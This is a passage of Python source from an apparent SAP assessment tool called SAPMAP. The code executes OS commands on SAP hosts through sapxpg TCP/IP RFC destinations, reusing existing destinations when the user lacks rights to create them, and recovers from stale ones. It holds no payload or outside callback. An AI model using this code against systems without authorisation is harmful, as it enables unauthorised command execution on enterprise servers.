    # (debug only) so the chunk loop does not spam. Policy denials get
    # the full TTL, transient failures a short TTL — see
    # _classify_sxpg_create_error_ttl. The "print once per cache
    # entry" invariant is approximate under concurrent callers on the
    # same node — CPython tuple assignment is atomic so the cache
    # never tears, but two threads can both observe already_printed=
    # False in the gap before the write and emit the banner twice.
    cached_err = getattr(node, "_sxpg_dest_cache_err", None)
    if cached_err is not None:
        err_msg, err_ts, already_printed, ttl_s = cached_err
        elapsed = time.time() - err_ts
        if elapsed < ttl_s:
            if not already_printed:
                print(f"[*] {node.sid}: Skipping TCP/IP dest create for "
                      f"{ttl_s}s — recent failure cached ({err_msg}). "
                      f"Further calls on this node short-circuit silently "
                      f"until the TTL expires. Restart SAPMAP to retry "
                      f"sooner if the cause has been fixed.")
                try:
                    node._sxpg_dest_cache_err = (
                        err_msg, err_ts, True, ttl_s)
                except Exception:
                    pass
            else:
                logger.debug(
                    f"{node.sid}: SXPG dest create still in failure "
                    f"window ({int(elapsed)}s < {ttl_s}s), returning "
                    f"cached error")
            result["error"] = f"TCP/IP dest creation (cached): {err_msg}"
            return result
        # TTL expired — clear and fall through to a fresh attempt.
        try:
            delattr(node, "_sxpg_dest_cache_err")
        except Exception:
            pass

    # Look for an existing self-referencing TCP/IP destination.  This
    # is critical when the connecting user lacks S_RFC_ADM (FL046 on
    # DEST_RFC_TCPIP_CREATE): if any sapxpg dest pointing at this host
    # already exists, we can reuse it instead of failing.
    dest_name = None
    # Issue #328: when the final execute_remote_command returns
    # PROGRAM_START_ERROR, we want to recreate only if the dest was
    # picked up by the RFCDES scan below (stale program-ID binding on
    # an inherited SM59 row). A dest create_tcpip_destination just made
    # inside this call cannot be stale by construction — skip the
    # retry there to avoid loops on a persistent systemic denial.
    reused_from_rfcdes = False
    try:
        with _get_connection(node, creds, prefer=prefer) as conn:
            try:
                table_result = conn.call(
                    "RFC_READ_TABLE",
                    QUERY_TABLE="RFCDES",
                    DELIMITER="|",
                    FIELDS=[{"FIELDNAME": "RFCDEST"}, {"FIELDNAME": "RFCTYPE"},
                            {"FIELDNAME": "RFCOPTIONS"}],
                    OPTIONS=[{"TEXT": "RFCTYPE = 'T'"}],
                    ROWCOUNT=500,
                )
                # Collect candidate host strings the dest might point at:
                # short hostname, FQDN, IP, "localhost", "127.0.0.1".  We
                # do a substring match (case-insensitive) on RFCOPTIONS.
                host_aliases = set()
                for h in (node.ip, node.hostname,
                          getattr(node, "fqdn", "") or ""):
                    if h:
                        h = h.strip().upper()
                        host_aliases.add(h)
                        # Add the short hostname (before the first dot)
                        if "." in h:
                            host_aliases.add(h.split(".", 1)[0])
                host_aliases.update({"LOCALHOST", "127.0.0.1"})

                # Prefix SAPMAP itself uses for dests targeting THIS node.
                own_prefix = f"SAPMAP_{node.sid.upper()}_"

                own_match = None       # SAPMAP-created for this exact SID
                alias_match = None     # operator-created, host alias hits
                for row in table_result.get("DATA", []):
                    line = row.get("WA", "") if isinstance(row, dict) else str(row)
                    parts = line.split("|")
                    if len(parts) < 3:
                        continue
                    name = parts[0].strip()
                    opts = parts[2].strip().upper()
                    # Must run sapxpg via gateway (program=sapxpg)
                    if "SAPXPG" not in opts:
                        continue
                    name_up = name.upper()
                    if name_up.startswith(own_prefix):
                        own_match = name
                        break  # best possible match — stop scanning
                    if name_up.startswith("SAPMAP_"):
                        # SAPMAP-named for a DIFFERENT SID — never reuse;
                        # would silently send commands to the wrong host.
                        continue
                    if alias_match is None and any(
                            h and h in opts for h in host_aliases):
                        alias_match = name

                if own_match:
                    dest_name = own_match
                    reused_from_rfcdes = True
                    print(f"[*] {node.sid}: Reusing SAPMAP-created "
                          f"TCP/IP dest {dest_name!r} for SXPG")
                elif alias_match:
                    dest_name = alias_match
                    reused_from_rfcdes = True
                    print(f"[*] {node.sid}: Reusing existing "
                          f"TCP/IP dest {dest_name!r} for SXPG")
            except Exception:
                pass  # RFC_READ_TABLE might not be available
    except Exception:
        pass

    # Create one if not found
    if not dest_name:
        # Pick the gateway port SNC-aware (#172): an SNC system exposes the
        # gateway on gw/snc_port (4800+NN) and firewalls the plain 33NN
        # gateway, so a self-referencing sapxpg dest must target the SNC
        # port — otherwise the registered-program connection lands on a
        # dead non-SNC port.
        gw_port = _resolve_gateway_service(node)
        # Issue #255 — SERVER_NAME + GATEWAY_HOST on the created TCP/IP
        # dest must be the host of the INSTANCE that owns gw_port (not
        # node.ip), so on a multi-host node the dest doesn't point at
        # the MS box that has no gateway.
        host = _sapxpg_dest_host(node, gw_port)
        if not host:
            result["error"] = "No IP/hostname for node"
            return result

        create_result = create_tcpip_destination(
            node, target_host=host, target_sid=node.sid,
            target_gw_port=gw_port, creds=creds,
            # Part 2 of #172: when the gateway enforces SNC, the
            # registered-program connection has to be SNC-secured
            # itself (SDEST E 017 at use if not).  Pass the node's
            # own partner name — the gate inside the helper decides.
            snc_partnername=getattr(node, "snc_partnername", "") or "",
        )
        if not create_result["success"]:
            result["error"] = f"Could not create TCP/IP dest: {create_result['message']}"
            # Issue #221: remember the failure on the node so the next
            # call in a loop short-circuits instead of retrying the
            # full RFCDES scan + create. Tuple is (message, ts,
            # already_printed_once, ttl_s) — the "printed" flag keeps
            # bulk callers from spamming the console with the same
            # explanation; ttl_s is picked per-error so a transient
            # network blip clears in 15 s but a persistent policy
            # denial (FL046 / SDEST refusal / bad creds) holds for the
            # full 300 s.
            _msg = create_result["message"]
            _ttl = _classify_sxpg_create_error_ttl(_msg)
            try:
                node._sxpg_dest_cache_err = (_msg, time.time(), False, _ttl)
            except Exception:
                pass
            return result
        dest_name = create_result["dest_name"]

    # Remember the dest for subsequent calls on this node.  Setting
    # an attribute on a dataclass instance is allowed (it doesn't
    # affect to_dict() because to_dict explicitly lists fields).
    try:
        node._sxpg_dest_cache = dest_name
        # Success supersedes any stale failure cache from a prior
        # attempt on this node — otherwise a transient failure that
        # the operator then resolved would leave _sxpg_dest_cache_err
        # dangling (harmless but misleading in debug dumps).
        try:
            delattr(node, "_sxpg_dest_cache_err")
        except Exception:
            pass
    except Exception:
        pass

    # Execute command via the destination
    res = execute_remote_command(node, dest_name, command, params, creds, prefer=prefer,
                                 long_params=long_params)

    # Issue #328 — stale-destination recovery on the reused-via-RFCDES
    # path: when the SM59 row was picked up by the scan above and the
    # call comes back with PROGRAM_START_ERROR, the gateway's
    # registered sapxpg program ID against that row is dead. Delete
    # the stale row, create a fresh destination, retry once, and
    # memoize the new name so bulk callers don't hit the same slow
    # path again. Freshly created dests from this very call skip the
    # retry (reused_from_rfcdes stays False) — their program binding
    # is live by construction, so a PROGRAM_START_ERROR there points
    # at a different root cause we should surface, not loop on.
    if _is_stale_sxpg_dest_error(res) and reused_from_rfcdes:
        print(f"[*] {node.sid}: Reused SXPG dest {dest_name!r} "
              f"returned PROGRAM_START_ERROR — the sapxpg program "
              f"binding is stale. Deleting the row and creating a "
              f"fresh destination, then retrying once.")
        _delete_sxpg_destination(node, dest_name, creds, prefer=prefer)
        for _attr in ("_sxpg_dest_cache", "_sxpg_dest_cache_err"):
            try:
                delattr(node, _attr)
            except Exception:
                pass
        gw_port = _resolve_gateway_service(node)
        host = _sapxpg_dest_host(node, gw_port)
        if not host:
            # Review finding (#328 ux-2): previously this branch
            # silently returned the original PROGRAM_START_ERROR with
            # no hint that the recovery itself gave up. Name the cause
            # so the operator doesn't wait on a recovery that never ran.
            print(f"[!] {node.sid}: stale-dest recovery aborted — no "
                  f"IP/hostname for node (cannot pick a target host "
                  f"for the fresh TCP/IP dest). Original "
                  f"PROGRAM_START_ERROR surfaced as-is.")
            return res
        create_result = create_tcpip_destination(
            node, target_host=host, target_sid=node.sid,
            target_gw_port=gw_port, creds=creds,
            snc_partnername=getattr(node, "snc_partnername", "") or "",
        )
        if not create_result.get("success"):
            # Review finding (#328 ux-2 + integration-2): previously
            # the create failure message was discarded and bulk callers
            # kept grinding the same RFCDES scan + create cycle on
            # every call. Surface the cause AND seed the negative
            # cache (mirrors the main create path at the top of this
            # function so a loop short-circuits for the classified TTL).
            _msg = create_result.get("message", "") or "unknown"
            print(f"[!] {node.sid}: stale-dest recovery aborted — "
                  f"fresh TCP/IP dest create failed ({_msg}). Original "
                  f"PROGRAM_START_ERROR surfaced as-is; bulk callers "
                  f"short-circuit via _sxpg_dest_cache_err TTL.")
            _ttl = _classify_sxpg_create_error_ttl(_msg)
            try:
                node._sxpg_dest_cache_err = (_msg, time.time(), False, _ttl)
            except Exception:
                pass
            return res
        fresh_dest = create_result["dest_name"]
        try:
            node._sxpg_dest_cache = fresh_dest
        except Exception:
            pass
        retry_res = execute_remote_command(
            node, fresh_dest, command, params, creds,
            prefer=prefer, long_params=long_params)
        if _is_stale_sxpg_dest_error(retry_res):
            # The retry on a FRESH dest also comes back stale — the
            # gateway's registered sapxpg is gone for a reason that
            # outlives any single SM59 row (kernel misconfig, program
            # entry missing from /usr/sap/<SID>/SYS/exe/run, GW ACL
            # block). Make sure the operator sees the recovery ran
            # and did not fix it — the surfaced error tells them to
            # dig into the gateway side, not into SM59 again.
            print(f"[!] {node.sid}: stale-dest recovery completed — "
                  f"fresh dest {fresh_dest!r} ALSO returned "
                  f"PROGRAM_START_ERROR. The gateway's sapxpg program "
                  f"registration is broken for all callers; this is "
                  f"not a stale-SM59-row issue. Check the gateway "
                  f"(/usr/sap/<SID>/SYS/exe/run/sapxpg entry, "
                  f"gw/internal_hosts, GW ACLs).")
            # Issue #328 follow-up: stamp the broken-gateway short-
            # circuit TTL so the caller's fallback chain (File
            # Browser's 12-variant ls loop that sparked this fix)
            # stops creating a fresh SAPMAP_<SID>_* row per attempt.
            # Clear the positive cache too — the memoized fresh_dest
            # is useless, keeping it would send the next cached-path
            # call back through delete + recreate before the fast-
            # path short-circuit above would catch it.
            try:
                node._sxpg_broken_gateway_until = (
                    time.time(), fresh_dest)
            except Exception:
                pass
            try:
                delattr(node, "_sxpg_dest_cache")
            except Exception:
                pass
            # Delete the useless fresh_dest too — it was created
            # inside this call, the gateway was broken from the
            # moment we created it, and leaving it around pollutes
            # SM59 without any upside. Best-effort: visible failure
            # via _delete_sxpg_destination's own diagnostic.
            _delete_sxpg_destination(
                node, fresh_dest, creds, prefer=prefer)
        return retry_res

    return res
